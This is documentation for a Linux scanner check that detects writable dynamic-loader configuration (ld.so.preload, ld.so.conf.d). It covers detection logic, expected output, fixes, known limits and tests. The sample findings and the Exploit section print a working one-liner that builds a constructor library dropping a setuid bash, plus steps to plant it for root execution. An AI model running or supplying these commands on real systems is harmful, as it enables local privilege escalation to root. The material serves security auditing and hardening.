# T-10 — Writable dynamic-loader config (ld.so.preload, ld.so.conf.d)

ATT&CK: T1574.006. Package: `checks/pkg/dynamicloader`.

## What it looks for

The dynamic loader reads these files before anything else, for **every** dynamically
linked process — including root's cron jobs, `sudo`, and setuid binaries — so whoever
controls them runs code as whoever runs the next program.

**1. `/etc/ld.so.preload`** (only when it exists as a regular file, `t.StatFile`):

- the file itself, via `t.Writable(perm, …)`;
- then `libraryFindings`: the file is read and split the way glibc splits it — on any
  run of spaces, tabs, newlines, carriage returns **or colons** (`preloadEntries`) —
  and only tokens beginning with `/` are kept, de-duplicated. For each entry:
  - if the library exists and is writable → report the library;
  - otherwise (missing, or read-only) → `stat` its **parent directory** and report it
    when writable, because creating or replacing the file there is enough.

**2. `/etc/ld.so.conf` and `/etc/ld.so.conf.d/*.conf`** (`ldConfigFindings`), which
define the loader's library search path:

- each config file, via `t.Writable` — appending a directory you control to the search
  path lets you shadow a real library;
- every directory those files list (`ldConfigDirs`: non-empty lines starting with `/`,
  skipping comments and `include` lines), de-duplicated across files, reported when the
  directory itself is writable.

All findings use the membership- and mount-aware `t.Writable`, with root as the victim;
the list is sorted by path. The two halves are independent: a host with no
`/etc/ld.so.preload` is still checked for a writable loader config.

## Severity

No finding in this package sets `Sev` and none carries capabilities, so
`Finding.Severity()` applies: `Actor` is always set and `Gains` is `root`, so **every
T-10 finding is CRITICAL**.

## Not reported

| Suppression | Where |
|---|---|
| A missing `/etc/ld.so.preload` (the normal state) — no preload findings at all | `scan` (`t.StatFile` → `exists=false`) |
| Non-regular files (a preload path that is a device, socket or dangling symlink) | `t.StatFile` |
| Relative preload entries (`relative/lib.so`) — the loader honours only absolute paths | `preloadEntries` |
| Duplicate preload entries and duplicate search directories | `seen` / `seenDir` maps |
| The directory of a preloaded library that is itself writable (the library finding wins) | `libraryFindings` (`continue`) |
| `include` lines in a loader config (the standard target, `/etc/ld.so.conf.d/*.conf`, is scanned directly) and comment lines | `ldConfigDirs` |
| A listed search path that does not exist or is not a directory | `ldConfigFindings` (`t.Stat` error / `!IsDir`) |
| Files in `/etc/ld.so.conf.d` that do not end in `.conf`, and subdirectories | `ldConfigFindings` |
| Group-write to the `root` group, to an admin group (`sudo`, `wheel`, `admin`, `root`), or to a group with no non-root member | `probe.Target.Writers` → `GroupConfersAccess` |
| Owner-write by root | `probe.Writers` |
| Any writable mode on a read-only mount | `probe.Target.Writers` |

## Expected output

In the blocks below the long `printf … gcc -shared -fPIC -o /tmp/hook.so /tmp/h.c`
prefix is the `buildHook` constant from `dynamicloader.go`, printed verbatim.

### (a1) Writable `/etc/ld.so.preload`

Input — `/etc/ld.so.preload` at `0666 root:root`:

```text
[+] T-10 - Writable dynamic-loader config (ld.so.preload, ld.so.conf.d)
[!] /etc/ld.so.preload is writable by any user on the system (0666 root:root)
      severity: CRITICAL
      effect: run code as every user and as root, because the loader injects it into every dynamically linked process
      who:    any user on the system -> root
      abuse:  restrict write access: chown root:root /etc/ld.so.preload && chmod go-w /etc/ld.so.preload (or remove it)
      exploit:  printf '#include <stdlib.h>\n__attribute__((constructor)) void x(){setuid(0);system("cp /bin/bash /tmp/rb;chmod +s /tmp/rb");}' >/tmp/h.c && gcc -shared -fPIC -o /tmp/hook.so /tmp/h.c; echo /tmp/hook.so >> /etc/ld.so.preload   # next sudo/su/cron runs it as root
```

```text
true   T-10   Writable dynamic-loader config (ld.so.preload, ld.so.conf.d)
```

```text
  T-10 /etc/ld.so.preload is writable by any user on the system (0666 root:root) -> run code as every user and as root, because the loader injects it into every dynamically linked process
  T-10 severity: CRITICAL
  T-10 who:     any user on the system -> root
  T-10 abuse:   restrict write access: chown root:root /etc/ld.so.preload && chmod go-w /etc/ld.so.preload (or remove it)
  T-10 exploit:   printf '#include <stdlib.h>\n__attribute__((constructor)) void x(){setuid(0);system("cp /bin/bash /tmp/rb;chmod +s /tmp/rb");}' >/tmp/h.c && gcc -shared -fPIC -o /tmp/hook.so /tmp/h.c; echo /tmp/hook.so >> /etc/ld.so.preload   # next sudo/su/cron runs it as root
       see docs/T-10-writable-ld-so-preload.md
```

### (a2) A preload entry whose directory is writable

Input — `/etc/ld.so.preload` at `0644 root:root` containing `/opt/hooks/agent.so`,
which does not exist, with `/opt/hooks` at `0777 root:root`:

```text
[+] T-10 - Writable dynamic-loader config (ld.so.preload, ld.so.conf.d)
[!] /opt/hooks is writable by any user on the system (0777 root:root)
      severity: CRITICAL
      effect: holds the preloaded library /opt/hooks/agent.so, which can be added or replaced
      who:    any user on the system -> root
      abuse:  restrict write access: chown root:root /opt/hooks && chmod go-w /opt/hooks (or remove it)
      exploit:  printf '#include <stdlib.h>\n__attribute__((constructor)) void x(){setuid(0);system("cp /bin/bash /tmp/rb;chmod +s /tmp/rb");}' >/tmp/h.c && gcc -shared -fPIC -o /tmp/hook.so /tmp/h.c; cp /tmp/hook.so /opt/hooks/agent.so
```

```text
true   T-10   Writable dynamic-loader config (ld.so.preload, ld.so.conf.d)
```

```text
  T-10 /opt/hooks is writable by any user on the system (0777 root:root) -> holds the preloaded library /opt/hooks/agent.so, which can be added or replaced
  T-10 severity: CRITICAL
  T-10 who:     any user on the system -> root
  T-10 abuse:   restrict write access: chown root:root /opt/hooks && chmod go-w /opt/hooks (or remove it)
  T-10 exploit:   printf '#include <stdlib.h>\n__attribute__((constructor)) void x(){setuid(0);system("cp /bin/bash /tmp/rb;chmod +s /tmp/rb");}' >/tmp/h.c && gcc -shared -fPIC -o /tmp/hook.so /tmp/h.c; cp /tmp/hook.so /opt/hooks/agent.so
       see docs/T-10-writable-ld-so-preload.md
```

If the library **exists** and is writable, the finding names the `.so` instead:
`[!] /usr/lib/rootcheck.so is writable by members of group shadow (0664 root:shadow)`,
`effect: is preloaded by /etc/ld.so.preload, so replacing it runs code with the
victim's privileges`, `exploit:  cp /tmp/hook.so /usr/lib/rootcheck.so   # replace the
preloaded library` — and the directory is then not reported.

### (a3) Writable loader-config fragment

Input — `/etc/ld.so.conf.d/mylibs.conf` at `0666 root:root` listing `/opt/lib`:

```text
[+] T-10 - Writable dynamic-loader config (ld.so.preload, ld.so.conf.d)
[!] /etc/ld.so.conf.d/mylibs.conf is writable by any user on the system (0666 root:root)
      severity: CRITICAL
      effect: is a dynamic-loader config; append a directory you control to the library search path
      who:    any user on the system -> root
      abuse:  restrict write access: chown root:root /etc/ld.so.conf.d/mylibs.conf && chmod go-w /etc/ld.so.conf.d/mylibs.conf (or remove it)
      exploit:  echo /tmp/evil >> /etc/ld.so.conf.d/mylibs.conf; mkdir -p /tmp/evil; printf '#include <stdlib.h>\n__attribute__((constructor)) void x(){setuid(0);system("cp /bin/bash /tmp/rb;chmod +s /tmp/rb");}' >/tmp/h.c && gcc -shared -fPIC -o /tmp/hook.so /tmp/h.c; cp /tmp/hook.so /tmp/evil/   # then: ldconfig (root runs it, or it runs on boot)
```

```text
true   T-10   Writable dynamic-loader config (ld.so.preload, ld.so.conf.d)
```

```text
  T-10 /etc/ld.so.conf.d/mylibs.conf is writable by any user on the system (0666 root:root) -> is a dynamic-loader config; append a directory you control to the library search path
  T-10 severity: CRITICAL
  T-10 who:     any user on the system -> root
  T-10 abuse:   restrict write access: chown root:root /etc/ld.so.conf.d/mylibs.conf && chmod go-w /etc/ld.so.conf.d/mylibs.conf (or remove it)
  T-10 exploit:   echo /tmp/evil >> /etc/ld.so.conf.d/mylibs.conf; mkdir -p /tmp/evil; printf '#include <stdlib.h>\n__attribute__((constructor)) void x(){setuid(0);system("cp /bin/bash /tmp/rb;chmod +s /tmp/rb");}' >/tmp/h.c && gcc -shared -fPIC -o /tmp/hook.so /tmp/h.c; cp /tmp/hook.so /tmp/evil/   # then: ldconfig (root runs it, or it runs on boot)
       see docs/T-10-writable-ld-so-preload.md
```

A writable **search directory** listed in such a fragment reports the directory:
`[!] /opt/lib is writable by any user on the system (0777 root:root)`,
`effect: sits on the dynamic loader's library search path: a planted .so is loaded into
dynamically linked root processes, running code as root`, with the `buildHook` command
followed by `; cp /tmp/hook.so /opt/lib/   # shadow a library linked by a root process`.

A path **owned** by a non-root account rather than mode-writable renders as
`is owned by <owner>, who can rewrite it (<mode> <owner:group>)`, actor
`its owner <owner>`.

### (b) Clean host

No preload file, and root-owned `0644` loader configs listing root-owned directories:

```text
[+] T-10 - Writable dynamic-loader config (ld.so.preload, ld.so.conf.d)
```

```text
false  T-10   Writable dynamic-loader config (ld.so.preload, ld.so.conf.d)
```

### (c) Error / unavailable

**T-10 never returns `probe.Unavailable`.** Every read and stat error is treated as
"nothing to report here". The only `error` status comes from a panic caught by the
runner:

```text
[error] could not complete: the check panicked: <panic value>
```

```text
error  T-10   Writable dynamic-loader config (ld.so.preload, ld.so.conf.d)
```

## Confirm by hand

The scanner prints a per-finding `confirm:` line: `namei -l <path>`, which lists the mode and
owner of every component on the way to the target — confirming its writability and the
searchability of each parent directory (reachability) in one command.


```sh
ls -l /etc/ld.so.preload 2>/dev/null && cat /etc/ld.so.preload
for lib in $(tr ' :\t' '\n' < /etc/ld.so.preload 2>/dev/null | grep '^/'); do
  ls -l "$lib" 2>/dev/null; ls -ld "$(dirname "$lib")"
done
ls -l /etc/ld.so.conf /etc/ld.so.conf.d/
grep -hv '^\s*\(#\|include\)' /etc/ld.so.conf /etc/ld.so.conf.d/*.conf | xargs -r ls -ld
```

A live preload entry proves itself: while a non-loadable library is listed, every
command on the host prints
`ERROR: ld.so: object '…' from /etc/ld.so.preload cannot be preloaded … ignored`.

## Exploit

The command strings the finding prints, in order of use:

1. Build the constructor library once — the `buildHook` one-liner compiles
   `/tmp/hook.so`, whose constructor drops a setuid copy of `bash` at `/tmp/rb`.
2. Writable preload file: `echo /tmp/hook.so >> /etc/ld.so.preload`; the next
   `sudo`/`su`/cron process loads it as root, then `/tmp/rb -p`.
3. Writable preloaded library: `cp /tmp/hook.so <entry>` (replace it in place).
4. Writable directory of a preload entry: `cp /tmp/hook.so <entry>` (create it).
5. Writable loader config: `echo /tmp/evil >> <conf>`, put `hook.so` in `/tmp/evil`,
   and wait for `ldconfig` (run by root on package installs and at boot).
6. Writable search directory: `cp /tmp/hook.so <dir>/` under the name of a library a
   root process links against.

Note that `/etc/ld.so.preload` applies to setuid binaries as well, so the usual
`LD_PRELOAD` sanitising of the secure execution mode does not help here.

## Fix

```sh
rm -f /etc/ld.so.preload                       # if nothing legitimate needs it
chown root:root /etc/ld.so.preload && chmod 644 /etc/ld.so.preload
chown root:root /etc/ld.so.conf /etc/ld.so.conf.d/*.conf && chmod 644 /etc/ld.so.conf /etc/ld.so.conf.d/*.conf
chown root:root <library> <its directory> && chmod 755 <its directory> && chmod 644 <library>
ldconfig
```

If a monitoring or EDR agent owns the preload entry, keep the file root-owned and
unwritable by its group, and verify the library belongs to that package
(`dpkg -S`/`rpm -qf $(cat /etc/ld.so.preload)`). Entries pointing into `/tmp`,
`/dev/shm` or `/var/tmp`, or at deleted files, are the classic rootkit signature.

## Known limits

- **Sticky directories are not excluded.** A preloaded library that exists but is
  read-only inside a sticky `1777` directory is reported as replaceable, although the
  sticky bit stops a non-owner unlinking it (T-07's `dirReplaceable` does check this).
- **A writable `/etc` or `/etc/ld.so.conf.d` is not reported.** Creating
  `/etc/ld.so.preload`, or adding a new `.conf` fragment, is just as good as writing an
  existing one; only existing files are inspected.
- **`include` targets are not followed.** Only the standard `/etc/ld.so.conf.d/*.conf`
  is scanned, so a config that includes some other directory hides those fragments and
  the directories they add.
- **Comments are not stripped from the preload file.** `preloadEntries` keeps any
  whitespace- or colon-separated token starting with `/`, so a "commented out" line
  still contributes an entry (which matches glibc, but means
  `# /usr/lib/old.so` can produce a finding through its directory).
- **`/etc/ld.so.cache` is not inspected**, and no attempt is made to see whether a
  planted name would actually shadow a real library earlier in the search order.
- **Architecture-specific and hwcaps subdirectories** of a listed path are not walked.

## Tests

`dynamicloader_test.go` (10 test functions):

| Test | What it pins |
|---|---|
| `TestNoPreloadFileIsClean` | no preload file and no configs → `Not exploitable` |
| `TestReadOnlyPreloadIsClean` | `0644` preload naming a `0644` root-owned library passes |
| `TestWritablePreloadFile` | `0666` preload file is reported with the injection effect |
| `TestWritablePreloadedLibrary` | `0664 root:shadow` library (group **has** a member) is reported, and its directory is not also reported |
| `TestMissingLibraryInWritableDirectory` | a missing entry in a `0777` directory reports the directory |
| `TestColonSeparatedEntriesAreInspected` | `a.so:b.so` — the entry after the colon is still checked |
| `TestCommentsAndRelativeEntriesAreSkipped` | a commented entry and `relative/lib.so` produce nothing (the relative one by parsing; the commented one only because its path and directory do not exist) |
| `TestWritableLdSoConfDFileIsCritical` | `0666 /etc/ld.so.conf.d/mylibs.conf` → CRITICAL |
| `TestWritableLdSearchDirFlagged` | a `0777` directory listed in a fragment is reported |
| `TestLdConfigRootOwnedIsClean` | root-owned config plus root-owned search dir passes, and `include` lines are not treated as directories |
